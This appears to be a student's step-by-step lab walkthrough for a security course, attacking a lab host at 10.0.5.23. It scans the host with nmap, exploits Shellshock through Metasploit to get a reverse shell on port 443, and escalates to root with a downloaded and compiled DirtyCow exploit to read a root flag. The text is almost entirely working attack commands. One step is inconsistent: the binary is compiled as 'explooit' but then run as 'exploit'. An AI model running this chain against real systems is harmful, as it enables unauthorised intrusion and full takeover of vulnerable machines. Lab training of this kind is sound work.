# Lab 11.1 - Metasploit
## METASPLOITING CUPCAKE (Revisiting Cupcake)

* In kali open two terminal windows
```
* Terminal Window 1
mkdir week11
cd week11
ping 10.0.5.23
sudo nmap -sS -vvv 10.0.5.23
sudo nmap -sC -sV 10.0.5.23 -p 22,80
```
```
* Terminal Window 2
cd week11
curl http://10.0.5.23
curl http://10.0.5.23/cgi-bin/status
```
* Googled Apache version
* https://www.exploit-db.com/exploits/34900
```
* Terminal Window 3
sudo msfconsole
use exploit/multi/http/apache_mod_cgi_bash_env_exec
show options
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
show payloads
ip a
set LHOST wg0
set LPORT 443
exploit
background
sessions -i
sessions -i 1
getuid
shell
id
pwd
```
*https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys#method-1-python-pty-module
```
* Terminal Window 3 (in metasploit)
python -c 'import pty; pty.spawn("/bin/bash")'
pwd
cat /etc/passwd
uname -a
```
https://github.com/firefart/dirtycow
```
* Terminal Window 2
wget https://raw.githubusercontent.com/Firefart/dirtycow/master/dirty.c
ls
```
```
* Terminal Window 3
^c, y, you should now be in meterpreter again
upload /home/champuser/week11/dirty.c /tmp/dirty.c
shell
python -c 'import pty; pty.spawn("/bin/bash")'
cd /tmp
ls
gcc dirty.c -o explooit -lcrypt -lpthread
ls
chmod +x exploit
./exploit
^c, y
shell
python -c 'import pty; pty.spawn("/bin/bash")'
su firefart
id
cd /root
ls
cat root-flag.txt
ls /home
```